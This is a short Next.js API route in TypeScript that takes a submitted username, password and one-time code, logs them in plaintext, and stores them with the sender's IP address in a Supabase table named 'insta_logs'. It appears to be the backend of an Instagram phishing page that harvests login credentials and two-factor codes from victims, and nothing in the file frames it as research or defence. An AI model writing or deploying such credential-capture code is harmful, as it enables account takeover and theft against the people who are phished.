import { createClient } from '@supabase/supabase-js';
import { NextResponse } from 'next/server';

const supabase = createClient(
  process.env.NEXT_PUBLIC_SUPABASE_URL!,
  process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY!
);

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { username, password, otp } = body;
    const ip = request.headers.get('x-forwarded-for') || 'unknown';

    console.log("Attempting to insert:", { username, password, otp });

    const { error } = await supabase.from('insta_logs').insert([
      { username, password, otp_code: otp, ip_address: ip }
    ]);

    if (error) {
      console.log("SUPABASE ERROR:", error.message);
      return NextResponse.json({ error: error.message }, { status: 500 });
    }
    
    console.log("SUCCESS");
    return NextResponse.json({ success: true });
  } catch (err: any) {
    console.log("FATAL ERROR:", err.message);
    return NextResponse.json({ error: err.message }, { status: 500 });
  }
}